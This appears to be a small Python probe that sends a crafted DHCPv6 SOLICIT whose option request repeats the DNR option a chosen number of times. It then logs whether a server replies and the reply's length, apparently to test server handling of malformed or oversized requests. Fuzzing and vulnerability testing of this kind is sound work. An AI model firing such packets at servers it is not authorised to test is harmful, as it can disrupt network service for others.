import socket, struct, sys, os
IFACE, N = sys.argv[1], int(sys.argv[2])
s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("::", 546)); s.settimeout(6)
idx = socket.if_nametoindex(IFACE)
def opt(c,d): return struct.pack("!HH",c,len(d))+d
xid = os.urandom(3)
clientid = opt(1, b"\x00\x03\x00\x01\x06\x06\x06\x06\x06\x06")
oro = opt(6, struct.pack("!%dH" % N, *([144]*N)))   # ORO = DNR repeated N times
ia_na = opt(3, struct.pack("!III", 0x11223344, 0, 0))
pkt = struct.pack("!B",1)+xid+clientid+opt(8,b"\x00\x00")+oro+ia_na
s.sendto(pkt, ("ff02::1:2", 547, 0, idx))
print(f"sent SOLICIT oro_dnr_x{N} ({len(pkt)} bytes)", flush=True)
try:
    data,addr = s.recvfrom(65535)
    print(f"reply type={data[0]} len={len(data)} from {addr[0]}", flush=True)
except socket.timeout:
    print("no reply (timeout)", flush=True)
